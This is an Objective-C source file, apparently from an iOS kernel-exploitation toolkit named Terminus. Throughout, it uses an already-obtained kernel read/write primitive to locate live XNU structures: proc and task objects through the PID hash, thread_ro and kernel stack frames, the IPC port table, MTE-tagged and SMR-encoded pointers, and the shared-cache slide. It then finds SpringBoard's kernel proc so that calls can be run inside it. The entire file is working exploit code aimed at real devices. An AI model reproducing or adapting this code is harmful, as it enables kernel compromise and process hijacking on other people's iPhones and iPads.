// Part of Terminus, https://github.com/Revealer-team/Terminus
// Copyright (C) 2026 Terminus contributors. License: GPL-3.0.
// Modified for Terminus since 2026-12-28. See PROVENANCE.txt and
// LICENSE-Terminus-GPL-3.0.txt in Terminus/terminus.

#import "rc_layout.h"

#import "krw.h"
#import "krw_private.h"
#import "offsets_24a94425.h"

#import <dlfcn.h>
#import <mach-o/dyld.h>
#import <mach/mach.h>
#import <pthread.h>
#import <string.h>
#import <unistd.h>

extern int proc_listpids(uint32_t type, uint32_t typeInfo,
                         void *buffer, int bufferSize);
extern int proc_name(int pid, void *buffer, uint32_t bufferSize);

enum {
    RCProcAllPIDs = 1,
    RCProcPIDOffset = 0x60,
    RCProcPIDHashLinkOffset = 0xa0,
    RCProcListNextOffset = 0,
    RCProcROOffset = 0x18,
    RCProcROTaskOffset = 0x8,
    RCTaskThreadsOffset = 0x50,
    RCTaskItkSpaceOffset = 0x310,
    RCThreadROOwnerOffset = 0,
    RCThreadROTaskOffset = 0x28,
    RCIPCSpaceTableOffset = 0x48,
    RCIPCEntryObjectOffset = 0,
    RCIPCEntrySize = 0x18,
    RCIPCPortKobjectOffset = 0x50,
};

static RCDemoLayout gLayout;
static BOOL gLayoutReady;
static pid_t gSpringBoardPID = -1;
static uint64_t gSpringBoardProc;

static BOOL RCFail(NSString **error, NSString *message)
{
    if (error) *error = message;
    return NO;
}

extern bool gKernelUsesMTE;
/* Cyanide's single hardware MTE flag (device_has_mte()). Using it instead of a
 * partial list of non-MTE target enums keeps every non-MTE 42-bit kernel (all
 * M1 iPads, not just Air 5) on canonical pointers in RCPointerForAccess while
 * true MTE devices keep their tags, and leaves this file machine-independent. */
static BOOL RCKernelUsesMTE(void)
{
    return gKernelUsesMTE;
}

static BOOL RCRead(uint64_t address, void *output, size_t size)
{
    return krw_kreadbuf(address, output, size) == KRWStatusOK;
}

static uint64_t RCCanonicalize(uint64_t raw, uint32_t bits)
{
    if (bits != 39 && bits != 42) return 0;
    uint64_t mask = (UINT64_C(1) << bits) - 1;
    uint64_t value = raw & mask;
    if (value & (UINT64_C(1) << (bits - 1))) value |= ~mask;
    return value;
}

static uint64_t RCPointerForAccess(uint64_t raw, uint32_t bits)
{
    uint64_t canonical = RCCanonicalize(raw, bits);
    const uint64_t tagMask = UINT64_C(0x0f00000000000000);
    return bits == 42 && RCKernelUsesMTE() ?
        (canonical & ~tagMask) | (raw & tagMask) : canonical;
}

static BOOL RCKernelPointer(uint64_t value, uint32_t bits)
{
    uint64_t canonical = RCCanonicalize(value, bits);
    if (bits == 39) {
        uint64_t top = canonical >> 32;
        return canonical != 0 && top >= UINT64_C(0xffffffc0) &&
            top <= UINT64_C(0xfffffff0);
    }
    uint64_t top = canonical >> 32;
    return canonical != 0 && top >= UINT64_C(0xfffffc00) &&
        top <= UINT64_C(0xfffffeff);
}

static BOOL RCReadPointer(uint64_t address, uint32_t bits, uint64_t *value)
{
    uint64_t raw = 0;
    if (!RCRead(address, &raw, sizeof(raw))) return NO;
    uint64_t resolved = RCPointerForAccess(raw, bits);
    if (!RCKernelPointer(resolved, bits)) return NO;
    *value = resolved;
    return YES;
}

static uint64_t RCDecodeSMRPointer(uint64_t raw, uint32_t bits)
{
    if (bits == 39) {
        uint64_t value = RCCanonicalize(raw, bits);
        const uint64_t smrBit = UINT64_C(2) << 37;
        const uint64_t compact = UINT64_C(0xffffffffffffc000) & ~smrBit;
        const uint64_t pointer = UINT64_C(0xffffffffffffffe0) & ~smrBit;
        if ((value & smrBit) == 0) {
            if (value) value = (value & compact) | smrBit;
        } else {
            value = (value & pointer) | smrBit;
        }
        return RCCanonicalize(value, bits);
    }

    const uint64_t mask = (UINT64_C(1) << 42) - 1;
    const uint64_t sign = UINT64_C(1) << 41;
    uint64_t value = raw & mask;
    if ((value & sign) == 0) {
        if (!value) return 0;
        value = (value & ~UINT64_C(0x3fff) & ~sign) | sign;
    } else {
        value &= ~UINT64_C(0x1f);
    }
    uint64_t canonical = RCCanonicalize(value, bits);
    const uint64_t tagMask = UINT64_C(0x0f00000000000000);
    return RCKernelUsesMTE() ?
        (canonical & ~tagMask) | (raw & tagMask) : canonical;
}

static uint32_t RCPIDHash(uint32_t pid)
{
    pid ^= pid >> 16;
    pid *= UINT32_C(0x7feb352d);
    pid ^= pid >> 15;
    pid *= UINT32_C(0x846ca68b);
    pid ^= pid >> 16;
    return pid;
}

static BOOL RCResolveProc(const RCDemoLayout *layout, pid_t wanted,
                          uint64_t *proc, NSString **error)
{
    uint64_t descriptor = 0;
    if (!RCRead(layout->pid_hash_descriptor, &descriptor,
                sizeof(descriptor))) {
        return RCFail(error, @"could not read the PID-hash descriptor");
    }
    unsigned shift = (unsigned)((descriptor >> 48) & 0x3f);
    if (shift < 32 || shift > 63) {
        return RCFail(error, @"PID-hash descriptor has an invalid shift");
    }
    uint64_t mask = UINT64_MAX >> shift;
    if (mask < 7 || mask > UINT32_MAX || (mask & (mask + 1)) != 0) {
        return RCFail(error, @"PID-hash descriptor has an invalid mask");
    }
    // The descriptor stores its bucket-mask shift in bits 55:48. Its low
    // virtual-address bits identify the table, and a 42-bit kernel keeps the
    // table's four-bit MTE allocation tag in bits 59:56. Preserve that tag
    // when the socket primitive later asks the kernel to read the bucket.
    uint64_t table = RCPointerForAccess(
        descriptor, layout->kernel_va_bits);
    uint64_t index = RCPIDHash((uint32_t)wanted) & (uint32_t)mask;
    if (!RCKernelPointer(table, layout->kernel_va_bits) || index > mask) {
        return RCFail(error, @"PID-hash table address is invalid");
    }

    uint64_t rawLink = 0;
    if (!RCRead(table + index * sizeof(uint64_t), &rawLink,
                sizeof(rawLink))) {
        return RCFail(error, @"could not read the PID-hash bucket");
    }
    for (unsigned chain = 0; chain < 24 && rawLink; ++chain) {
        uint64_t link = RCPointerForAccess(
            rawLink, layout->kernel_va_bits);
        if (!RCKernelPointer(link, layout->kernel_va_bits) ||
            link < layout->proc_pid_hash_link) break;
        uint64_t candidate = link - layout->proc_pid_hash_link;
        uint32_t pid = UINT32_MAX;
        if (!RCRead(candidate + layout->proc_pid, &pid, sizeof(pid))) {
            return RCFail(error, @"could not validate a PID-hash entry");
        }
        if (pid == (uint32_t)wanted) {
            *proc = candidate;
            return YES;
        }
        if (!RCRead(link, &rawLink, sizeof(rawLink))) {
            return RCFail(error, @"could not follow the PID-hash chain");
        }
    }
    return RCFail(error, [NSString stringWithFormat:
        @"PID %d is absent from its kernel hash bucket", wanted]);
}

// Decode a pointer from an already-read kernel object snapshot using the
// exact same canonicalization and range check as RCReadPointer. Offsets that
// would cross the snapshot boundary fall back to a direct kernel read.
static BOOL RCSnapPointer(const uint8_t *buf, size_t size, uint32_t fieldOff,
                          uint32_t bits, uint64_t *value)
{
    if (fieldOff + sizeof(uint64_t) <= size) {
        uint64_t raw = 0;
        memcpy(&raw, buf + fieldOff, sizeof(raw));
        uint64_t resolved = RCPointerForAccess(raw, bits);
        if (!RCKernelPointer(resolved, bits)) return NO;
        *value = resolved;
        return YES;
    }
    return NO;
}

// kstackptr lives in machine_thread near upcb/contextData and holds the thread's
// blocked kernel stack saved-state frame. Every blocked thread satisfies the
// same frame relationship already relied on in the TRO stack scan: fp at
// kstack + (spOffset - 0x10) and saved sp at kstack + spOffset, with
// sp < fp < kstack and all three inside the thread's kernel stack window.
// A real kernel saved state also has an LR in the loaded kernel image; that
// separates the kstackptr field from neighbouring machine_thread fields that
// merely happen to contain a plausible fp/sp pair. Real tasks may expose only
// one or two blocked kernel frames, so one confirmation is enough. Choose the
// unique candidate with the most confirmations and fail closed on a tie.
static BOOL RCResolveKstackPtrOffset(RCDemoLayout *layout, uint64_t firstThread,
                                     const uint8_t *firstBuf, size_t firstSize)
{
    enum { RCKStackMin = 0x120, RCKStackMax = 0x178,
           RCKStackSlots = (RCKStackMax - RCKStackMin) / 8 + 1 };
    uint32_t counts[RCKStackSlots] = {0};
    uint32_t textCounts[RCKStackSlots] = {0};
    uint64_t visited[32] = {0};
    size_t visitedCount = 0;
    uint64_t cur = firstThread;
    const uint32_t bits = layout->kernel_va_bits;
    const uint32_t chain = layout->thread_task_threads;
    const uint32_t spOff = layout->arm_kernel_saved_state_sp;
    const KRWInfo info = krw_info();
    const uint64_t kernelTextLo = info.kernelBase;
    const uint64_t kernelTextHi = kernelTextLo + 0x08000000ULL;
    const BOOL haveKernelText = kernelTextLo != 0 &&
        kernelTextHi > kernelTextLo;
    if (!spOff || spOff < 0x10 || !chain) return NO;

    const KRWDuoRemoteCallOffsets *staticRow =
        KRWDuoRemoteCallOffsetsForCurrentTarget();
    const uint32_t staticKstack = staticRow ?
        staticRow->thread_machine_kstackptr : 0;
    if (staticKstack >= RCKStackMin && staticKstack <= RCKStackMax &&
        ((staticKstack - RCKStackMin) % 8) == 0) {
        layout->thread_machine_kstackptr = staticKstack;
        return YES;
    }

    while (cur && visitedCount < 32) {
        BOOL seen = NO;
        for (size_t k = 0; k < visitedCount; ++k)
            if (visited[k] == cur) { seen = YES; break; }
        if (seen) break;
        visited[visitedCount++] = cur;

        uint8_t tw[0x80];
        if (visitedCount == 1 && firstBuf && firstSize >= 0x180) {
            memcpy(tw, firstBuf + 0x100, sizeof(tw));
        } else if (!RCRead(cur + 0x100, tw, sizeof(tw))) {
            break;
        }
        for (uint32_t s = 0; s < RCKStackSlots; ++s) {
            uint32_t off = RCKStackMin + s * 8;
            uint64_t raw = 0;
            memcpy(&raw, tw + (off - 0x100), sizeof(raw));
            uint64_t kstack = RCPointerForAccess(raw, bits);
            if (!RCKernelPointer(kstack, bits) || (kstack & 7)) continue;
            uint8_t frames[0x20] = {0};
            if (!RCRead(kstack + (spOff - 0x10), frames, sizeof(frames)))
                continue;
            uint64_t fpRaw = 0, spRaw = 0;
            memcpy(&fpRaw, frames, sizeof(fpRaw));
            memcpy(&spRaw, frames + 0x10, sizeof(spRaw));
            uint64_t lrRaw = 0;
            memcpy(&lrRaw, frames + 8, sizeof(lrRaw));
            uint64_t fp = RCPointerForAccess(fpRaw, bits);
            uint64_t sp = RCPointerForAccess(spRaw, bits);
            uint64_t lr = RCCanonicalize(lrRaw, bits);
            if (RCKernelPointer(fp, bits) && RCKernelPointer(sp, bits) &&
                sp < fp && fp < kstack && (kstack - sp) <= 0x10000) {
                counts[s]++;
                if (haveKernelText && RCKernelPointer(lr, bits) &&
                    lr >= kernelTextLo && lr < kernelTextHi &&
                    (lr & 3) == 0) {
                    textCounts[s]++;
                }
            }
        }

        // task_threads is a LIST_ENTRY chain: le_next holds the next thread_t
        // base pointer (or NULL / queue head at the end), never a link address.
        uint64_t nextThread = 0;
        if (!RCReadPointer(cur + chain, bits, &nextThread) ||
            nextThread == layout->self_task + layout->task_threads ||
            nextThread == firstThread) break;
        if (!RCKernelPointer(nextThread, bits) || (nextThread & 7)) break;
        cur = nextThread;
    }

    uint32_t bestSlot = UINT32_MAX, bestCount = 0;
    BOOL useText = NO;
    for (uint32_t s = 0; s < RCKStackSlots; ++s) {
        if (textCounts[s] > bestCount) {
            bestSlot = s;
            bestCount = textCounts[s];
            useText = YES;
        }
    }
    if (bestSlot == UINT32_MAX) {
        for (uint32_t s = 0; s < RCKStackSlots; ++s) {
            if (counts[s] > bestCount) {
                bestSlot = s;
                bestCount = counts[s];
            }
        }
    }
    if (bestSlot == UINT32_MAX || bestCount == 0) return NO;
    // Prefer the kernel-text-validated score when any saved state provided
    // one; otherwise fall back to frame-only counts. Either way the winner
    // must be strictly unique. A one-off lookalike slot with fewer
    // confirmations is ignored, while a tied competing slot still fails.
    for (uint32_t s = 0; s < RCKStackSlots; ++s) {
        if (s == bestSlot) continue;
        const uint32_t other = useText ? textCounts[s] : counts[s];
        if (other == bestCount) return NO;
    }
    layout->thread_machine_kstackptr = RCKStackMin + bestSlot * 8;
    return YES;
}

static BOOL RCResolveTaskAndThread(RCDemoLayout *layout, NSString **error)
{
    uint64_t procRO = 0;
    uint64_t task = 0;
    uint64_t thread = 0;
    uint64_t selectedThread = 0;
    uint64_t selectedTRO = 0;
    uint64_t selectedOwner = 0;
    uint64_t selectedOwnerTask = 0;
    uint32_t selectedThreadTRO = 0;
    uint32_t selectedThreadROProc = 0;
    size_t matches = 0;

    // These proc, task, and thread_ro fields are common to every supported
    // XNU family. Follow only those owned objects. Snapshot the thread (0x600
    // bytes, already read whole by the PAC proof) and each candidate thread_ro
    // (0x30 bytes, covering owner/troProc/ownerTask) in single reads instead
    // of a dozen separate locked carrier exchanges per candidate.
    uint8_t threadBuf[0x600];
    if (!RCReadPointer(layout->self_proc + RCProcROOffset,
                       layout->kernel_va_bits, &procRO) ||
        !RCReadPointer(procRO + RCProcROTaskOffset,
                       layout->kernel_va_bits, &task) ||
        !RCReadPointer(task + RCTaskThreadsOffset,
                       layout->kernel_va_bits, &thread) ||
        !RCRead(thread, threadBuf, sizeof(threadBuf))) {
        return RCFail(error, @"live proc/task/thread anchors did not resolve");
    }
    for (uint32_t threadTRO = 0x3d0; threadTRO <= 0x448;
         threadTRO += 8) {
        uint32_t chain = threadTRO - 0x10;
        uint64_t predecessor = 0;
        if (!RCSnapPointer(threadBuf, sizeof(threadBuf), chain + 8,
                           layout->kernel_va_bits, &predecessor) ||
            predecessor != task + RCTaskThreadsOffset) continue;
        uint64_t tro = 0;
        uint64_t owner = 0;
        uint64_t ownerTask = 0;
        uint8_t troBuf[0x30];
        if (!RCSnapPointer(threadBuf, sizeof(threadBuf), threadTRO,
                           layout->kernel_va_bits, &tro) ||
            !RCRead(tro, troBuf, sizeof(troBuf)) ||
            !RCSnapPointer(troBuf, sizeof(troBuf), RCThreadROOwnerOffset,
                           layout->kernel_va_bits, &owner) ||
            !RCSnapPointer(troBuf, sizeof(troBuf), RCThreadROTaskOffset,
                           layout->kernel_va_bits, &ownerTask) ||
            owner != thread || ownerTask != task) continue;
        for (uint32_t troProc = 0x18; troProc <= 0x20; troProc += 8) {
            uint64_t ownerProc = 0;
            if (!RCSnapPointer(troBuf, sizeof(troBuf), troProc,
                               layout->kernel_va_bits, &ownerProc) ||
                ownerProc != layout->self_proc) continue;
            ++matches;
            selectedThread = thread;
            selectedTRO = tro;
            selectedOwner = owner;
            selectedOwnerTask = ownerTask;
            selectedThreadTRO = threadTRO;
            selectedThreadROProc = troProc;
        }
    }
    if (matches != 1) {
        return RCFail(error, [NSString stringWithFormat:
            @"live proc/task/thread layout is ambiguous (%zu matches)",
            matches]);
    }

    uint32_t threadChain = selectedThreadTRO - 0x10;
    uint32_t ctid = 0;
    BOOL ctidRead = NO;
    if (layout->thread_ctid + sizeof(ctid) <= sizeof(threadBuf)) {
        memcpy(&ctid, threadBuf + layout->thread_ctid, sizeof(ctid));
        ctidRead = YES;
    } else {
        ctidRead = RCRead(selectedThread + layout->thread_ctid,
                          &ctid, sizeof(ctid));
    }
    if (!ctidRead || ctid == 0 ||
        selectedOwner != selectedThread || selectedOwnerTask != task) {
        return RCFail(error, @"live thread relationship validation failed");
    }

    layout->self_task = task;
    layout->proc_ro = RCProcROOffset;
    layout->proc_ro_task = RCProcROTaskOffset;
    layout->task_threads = RCTaskThreadsOffset;
    layout->thread_task_threads = threadChain;
    layout->thread_t_tro = selectedThreadTRO;
    layout->thread_ro_owner = RCThreadROOwnerOffset;
    layout->thread_ro_proc = selectedThreadROProc;
    layout->thread_ro_task = RCThreadROTaskOffset;
    layout->thread_ro_exc_actions = RCThreadROTaskOffset + 8;

    layout->thread_mach_exc_os_reason = threadChain - 0x50;
    layout->thread_mach_exc_type = layout->thread_mach_exc_os_reason + 4;
    layout->thread_mach_exc_code = layout->thread_mach_exc_os_reason + 8;
    layout->thread_mach_exc_subcode =
        layout->thread_mach_exc_os_reason + 0x10;
    layout->thread_options = 0xc8;
    layout->thread_machine_flags = 0x100;
    layout->arm_kernel_saved_state_sp = 0x60;
    layout->thread_machine_kstackptr = 0;
    if (!RCResolveKstackPtrOffset(layout, thread, threadBuf,
                                  sizeof(threadBuf))) {
        return RCFail(error,
            @"live thread kstackptr frame proof was not unique");
    }
    layout->thread_rop_pid = layout->kernel_va_bits == 42 ? 0x1d0 : 0;
    layout->thread_jop_pid = layout->thread_rop_pid ?
        layout->thread_rop_pid + 8 : 0;
    layout->target = layout->kernel_va_bits == 42 ?
        RCDemoTargetDuo : RCDemoTargetLegacy;
    return YES;
}

static BOOL RCResolveIPC(RCDemoLayout *layout, NSString **error)
{
    mach_port_t taskPort = mach_task_self();
    uint64_t space = 0;
    uint64_t rawTable = 0;
    uint64_t port = 0;
    uint64_t object = 0;
    if (!RCReadPointer(layout->self_task + RCTaskItkSpaceOffset,
                       layout->kernel_va_bits, &space) ||
        !RCRead(space + RCIPCSpaceTableOffset, &rawTable,
                sizeof(rawTable))) {
        return RCFail(error, @"live task IPC anchors did not resolve");
    }
    uint64_t table = RCDecodeSMRPointer(rawTable, layout->kernel_va_bits);
    uint64_t entry = table +
        ((uint64_t)(uint32_t)taskPort >> 8) * RCIPCEntrySize;
    if (!RCKernelPointer(table, layout->kernel_va_bits) ||
        !RCReadPointer(entry + RCIPCEntryObjectOffset,
                       layout->kernel_va_bits, &port) ||
        !RCReadPointer(port + RCIPCPortKobjectOffset,
                       layout->kernel_va_bits, &object) ||
        object != layout->self_task) {
        return RCFail(error, @"live task port did not point back to its task");
    }
    layout->task_itk_space = RCTaskItkSpaceOffset;
    layout->ipc_space_table = RCIPCSpaceTableOffset;
    layout->ipc_entry_size = RCIPCEntrySize;
    layout->ipc_entry_object = RCIPCEntryObjectOffset;
    layout->ipc_port_kobject = RCIPCPortKobjectOffset;
    return YES;
}

static BOOL RCDyldSharedCacheSlide(uint32_t *slide)
{
    Dl_info info = {0};
    void *symbol = dlsym(RTLD_DEFAULT, "getpid");
    if (!symbol || dladdr(symbol, &info) == 0 || !info.dli_fbase) return NO;
    for (uint32_t index = 0; index < _dyld_image_count(); ++index) {
        if (_dyld_get_image_header(index) != info.dli_fbase) continue;
        intptr_t value = _dyld_get_image_vmaddr_slide(index);
        if (value < 0 || (uint64_t)value > UINT32_MAX) return NO;
        *slide = (uint32_t)value;
        return YES;
    }
    return NO;
}

static BOOL RCResolveSharedCacheSlide(RCDemoLayout *layout, NSString **error)
{
    uint32_t liveSlide = 0;
    if (!RCDyldSharedCacheSlide(&liveSlide) || liveSlide == 0) {
        return RCFail(error, @"could not read the live shared-cache slide");
    }
    // The task pointer carries the MTE tag of its allocation. A read that
    // crosses into the next page uses the old tag and can panic before RCRead
    // returns. Never request bytes beyond the page containing self_task.
    const size_t pageSize = (size_t)getpagesize();
    const size_t pageRemaining = pageSize -
        ((size_t)layout->self_task & (pageSize - 1));
    enum { RCSlideScanStart = 0x480, RCSlideScanEnd = 0x880 };
    uint32_t scanEnd = RCSlideScanEnd;
    if (RCKernelUsesMTE() &&
        (uint64_t)scanEnd + sizeof(uint32_t) > pageRemaining) {
        if (pageRemaining < sizeof(uint32_t)) {
            return RCFail(error, @"live task slide field is not in the task page");
        }
        scanEnd = (uint32_t)pageRemaining - (uint32_t)sizeof(uint32_t);
        if (scanEnd < RCSlideScanStart) {
            return RCFail(error, @"live task slide page has no scannable window");
        }
    }
    size_t matches = 0;
    uint32_t selected = 0;
    // The field can sit outside the old 0x620..0x660 window (real rows span
    // 0x494..0x840, and some are beyond the first page on MTE kernels). The
    // block read is page-bounded; if it fails, fall back to per-word reads.
    // Exactly one live match is still required.
    uint8_t slideWindow[RCSlideScanEnd - RCSlideScanStart + sizeof(uint32_t)] = {0};
    const size_t windowSize = (size_t)scanEnd - RCSlideScanStart +
        sizeof(uint32_t);
    if (RCRead(layout->self_task + RCSlideScanStart, slideWindow,
               windowSize)) {
        for (uint32_t offset = RCSlideScanStart; offset <= RCSlideScanEnd;
             offset += 4) {
            if (offset > scanEnd) break;
            uint32_t value = 0;
            memcpy(&value, slideWindow + (offset - RCSlideScanStart),
                   sizeof(value));
            if (value == liveSlide) {
                ++matches;
                selected = offset;
            }
        }
    } else {
        for (uint32_t offset = RCSlideScanStart; offset <= RCSlideScanEnd;
             offset += 4) {
            if (offset > scanEnd) break;
            uint32_t value = 0;
            if (RCRead(layout->self_task + offset, &value, sizeof(value)) &&
                value == liveSlide) {
                ++matches;
                selected = offset;
            }
        }
    }
    if (matches != 1) {
        return RCFail(error, [NSString stringWithFormat:
            @"live task shared-cache slide is ambiguous (%zu matches)",
            matches]);
    }
    layout->task_shared_region_slide = selected;
    return YES;
}

static BOOL RCResolveProcNames(RCDemoLayout *layout, NSString **error)
{
    char selfName[64] = {0};
    if (proc_name(getpid(), selfName, sizeof(selfName)) <= 0) {
        return RCFail(error, @"could not read this process name");
    }
    size_t nameSize = strnlen(selfName, sizeof(selfName)) + 1;
    if (nameSize < 2 || nameSize > sizeof(selfName)) {
        return RCFail(error, @"this process name is invalid");
    }

    enum { RCProcNameSearchStart = 0x500, RCProcNameSearchSize = 0x100 };
    uint8_t bytes[RCProcNameSearchSize] = {0};
    if (!RCRead(layout->self_proc + RCProcNameSearchStart,
                bytes, sizeof(bytes))) {
        return RCFail(error, @"could not inspect this process name fields");
    }
    for (uint32_t offset = 0;
         offset + nameSize <= sizeof(bytes) &&
         layout->proc_name_count < 4; ++offset) {
        if (memcmp(bytes + offset, selfName, nameSize) != 0) continue;
        layout->proc_name[layout->proc_name_count++] =
            RCProcNameSearchStart + offset;
    }
    if (layout->proc_name_count == 0) {
        return RCFail(error, @"live proc name fields were not found");
    }
    layout->proc_list_next = RCProcListNextOffset;
    return YES;
}

BOOL RCDemoResolveTarget(NSString **error)
{
    RCDemoLayout layout = {0};
    KRWRemoteCallStackLayout stack = {0};
    KRWInfo info = krw_info();
    if (!krw_is_ready() || info.kernelBase == 0 ||
        krw_pid_hash_descriptor(&layout.pid_hash_descriptor) != KRWStatusOK ||
        krw_remotecall_stack_layout(&stack) != KRWStatusOK) {
        return RCFail(error,
            @"KRW has no resolved process or RemoteCall code layout");
    }
    layout.tro_lock_return = stack.lockReturn;
    layout.tro_spill_from_fp = stack.spillFromFP;
    layout.thread_mutex_lck_mtx_data = stack.threadMutexOffset;
    layout.thread_ctid = stack.threadCtidOffset;
    layout.thread_ipc_active = stack.threadIPCActiveOffset;
    layout.thread_ast = stack.threadASTOffset;
    layout.task_exc_guard = stack.taskExcGuardOffset;
    layout.exception_action_size = stack.exceptionActionSize;
    layout.kernel_va_bits = (info.kernelBase >> 40) == 0xffffff ? 39 : 42;
    layout.proc_pid = RCProcPIDOffset;
    layout.proc_pid_hash_link = RCProcPIDHashLinkOffset;
    if (!RCResolveProc(&layout, getpid(), &layout.self_proc, error) ||
        !RCResolveTaskAndThread(&layout, error) ||
        !RCResolveIPC(&layout, error) ||
        !RCResolveProcNames(&layout, error) ||
        (layout.target == RCDemoTargetDuo &&
         !RCResolveSharedCacheSlide(&layout, error))) {
        memset(&gLayout, 0, sizeof(gLayout));
        gLayoutReady = NO;
        return NO;
    }
    // 39-bit kernels have a table value for the slide field, but it was wrong
    // on the iPhone 15 Pro (24B156, issue #49, PR #163). Prefer the field that
    // holds the live slide. Without exactly one match the table value stays, and
    // the session still compares both slides before it touches SpringBoard. The
    // A13 field is outside the searched range, so that path is left alone.
    if (layout.target != RCDemoTargetDuo &&
        !KRWDuoRemoteCallTargetIsA13(KRWDuoRemoteCallCurrentTarget())) {
        (void)RCResolveSharedCacheSlide(&layout, NULL);
    }
    gLayout = layout;
    gLayoutReady = YES;
    return YES;
}

RCDemoTarget RCDemoCurrentTarget(void)
{
    return gLayoutReady ? gLayout.target : RCDemoTargetUnsupported;
}

const RCDemoLayout *RCDemoCurrentLayout(void)
{
    return gLayoutReady ? &gLayout : NULL;
}

BOOL RCDemoResolveProcByPID(pid_t pid, uint64_t *proc, NSString **error)
{
    if (!gLayoutReady || pid <= 0 || !proc) {
        return RCFail(error, @"RemoteCall layout is not ready");
    }
    return RCResolveProc(&gLayout, pid, proc, error);
}

BOOL RCDemoResolveTaskForProc(uint64_t proc, uint64_t *task,
                              NSString **error)
{
    if (!gLayoutReady || !RCKernelPointer(proc, gLayout.kernel_va_bits) ||
        !task) {
        return RCFail(error, @"RemoteCall layout is not ready");
    }
    uint64_t procRO = 0;
    uint64_t candidate = 0;
    uint64_t thread = 0;
    uint64_t tro = 0;
    uint64_t ownerProc = 0;
    uint64_t ownerTask = 0;
    uint64_t predecessor = 0;
    if (!RCReadPointer(proc + gLayout.proc_ro, gLayout.kernel_va_bits,
                       &procRO) ||
        !RCReadPointer(procRO + gLayout.proc_ro_task,
                       gLayout.kernel_va_bits, &candidate) ||
        !RCReadPointer(candidate + gLayout.task_threads,
                       gLayout.kernel_va_bits, &thread) ||
        !RCReadPointer(thread + gLayout.thread_t_tro,
                       gLayout.kernel_va_bits, &tro) ||
        !RCReadPointer(tro + gLayout.thread_ro_proc,
                       gLayout.kernel_va_bits, &ownerProc) ||
        !RCReadPointer(tro + gLayout.thread_ro_task,
                       gLayout.kernel_va_bits, &ownerTask) ||
        !RCReadPointer(thread + gLayout.thread_task_threads + 8,
                       gLayout.kernel_va_bits, &predecessor) ||
        ownerProc != proc || ownerTask != candidate ||
        predecessor != candidate + gLayout.task_threads) {
        return RCFail(error, @"proc/task/thread relationship did not match");
    }
    *task = candidate;
    return YES;
}

pid_t RCDemoPIDForName(const char *name)
{
    if (!name || !*name) return -1;
    BOOL springBoard = strcmp(name, "SpringBoard") == 0;
    if (springBoard && gSpringBoardPID > 1 && gLayoutReady) {
        uint64_t proc = 0;
        if (RCResolveProc(&gLayout, gSpringBoardPID, &proc, NULL) &&
            proc == gSpringBoardProc) return gSpringBoardPID;
        gSpringBoardPID = -1;
        gSpringBoardProc = 0;
    }
    int bytes = proc_listpids(RCProcAllPIDs, 0, NULL, 0);
    if (bytes > 0) {
        NSMutableData *storage =
            [NSMutableData dataWithLength:(NSUInteger)bytes];
        bytes = proc_listpids(RCProcAllPIDs, 0, storage.mutableBytes, bytes);
        if (bytes > 0) {
            pid_t *pids = storage.mutableBytes;
            size_t count = (size_t)bytes / sizeof(*pids);
            for (size_t index = 0; index < count; ++index) {
                if (pids[index] <= 1) continue;
                char processName[64] = {0};
                if (proc_name(pids[index], processName,
                              sizeof(processName)) > 0 &&
                    strcmp(processName, name) == 0) {
                    if (springBoard) {
                        gSpringBoardPID = pids[index];
                        RCResolveProc(&gLayout, gSpringBoardPID,
                                      &gSpringBoardProc, NULL);
                    }
                    return pids[index];
                }
            }
        }
    }

    // Third-party apps can receive a filtered process list. proc_name still
    // accepts a caller-supplied PID, so probe the Darwin PID range without a
    // kernel read. SpringBoard is normally found in the first range.
    static const pid_t limits[] = {4096, 99999};
    pid_t first = 2;
    for (size_t range = 0; range < sizeof(limits) / sizeof(limits[0]);
         ++range) {
        for (pid_t pid = first; pid <= limits[range]; ++pid) {
            char processName[64] = {0};
            if (proc_name(pid, processName, sizeof(processName)) > 0 &&
                strcmp(processName, name) == 0) {
                if (springBoard) {
                    gSpringBoardPID = pid;
                    RCResolveProc(&gLayout, gSpringBoardPID,
                                  &gSpringBoardProc, NULL);
                }
                return pid;
            }
        }
        first = limits[range] + 1;
    }
    if (!gLayoutReady || gLayout.proc_name_count == 0) return -1;

    // New processes are inserted at the process-list head. Start at this app
    // and follow older processes. SpringBoard predates the app, so this never
    // needs a global list-head address or an unowned starting pointer.
    uint64_t proc = gLayout.self_proc;
    size_t wantedSize = strnlen(name, 63) + 1;
    if (wantedSize < 2 || wantedSize > 64) return -1;
    for (unsigned count = 0; count < 4096 && proc; ++count) {
        uint32_t pid = UINT32_MAX;
        if (!RCRead(proc + gLayout.proc_pid, &pid, sizeof(pid)) ||
            pid > 99999) break;
        for (uint32_t index = 0; index < gLayout.proc_name_count; ++index) {
            char processName[64] = {0};
            if (!RCRead(proc + gLayout.proc_name[index], processName,
                        wantedSize)) return -1;
            if (memcmp(processName, name, wantedSize) == 0) {
                if (springBoard) {
                    gSpringBoardPID = (pid_t)pid;
                    gSpringBoardProc = proc;
                }
                return (pid_t)pid;
            }
        }
        uint64_t next = 0;
        if (!RCReadPointer(proc + gLayout.proc_list_next,
                           gLayout.kernel_va_bits, &next) ||
            next == proc) break;
        proc = next;
    }

    // Also walk newer processes (toward allproc head via p_list.le_prev at +8)
    // so targets launched after Samae (such as CarPlay) are found even on
    // profiles without a static allproc address. Stop before dereferencing the
    // list head by validating each predecessor as a live proc/task pair.
    proc = gLayout.self_proc;
    for (unsigned count = 0; count < 4096 && proc; ++count) {
        uint64_t prev = 0;
        if (!RCReadPointer(proc + gLayout.proc_list_next + 8,
                           gLayout.kernel_va_bits, &prev) ||
            prev == proc) break;
        uint64_t backNext = 0;
        if (!RCReadPointer(prev + gLayout.proc_list_next,
                           gLayout.kernel_va_bits, &backNext) ||
            backNext != proc) break;
        uint64_t prevTask = 0;
        if (!RCDemoResolveTaskForProc(prev, &prevTask, NULL)) break;
        uint32_t pid = UINT32_MAX;
        if (!RCRead(prev + gLayout.proc_pid, &pid, sizeof(pid)) ||
            pid > 99999) break;
        for (uint32_t index = 0; index < gLayout.proc_name_count; ++index) {
            char processName[64] = {0};
            if (!RCRead(prev + gLayout.proc_name[index], processName,
                        wantedSize)) return -1;
            if (memcmp(processName, name, wantedSize) == 0) {
                if (springBoard) {
                    gSpringBoardPID = (pid_t)pid;
                    gSpringBoardProc = prev;
                }
                return (pid_t)pid;
            }
        }
        proc = prev;
    }
    NSLog(@"[Demo] proc walk did not find %s", name);
    return -1;
}

// The legacy Duo engine still carries fields that the upstream resolver does
// not derive (VM/pmap, uthread/sigacts, CPU accounting, CPU data). Keep the
// per-device base for those, but make the live 42-bit layout authoritative for
// every process/task/thread/IPC field it does prove. All callers share this
// effective copy, including the worker I/O thread.
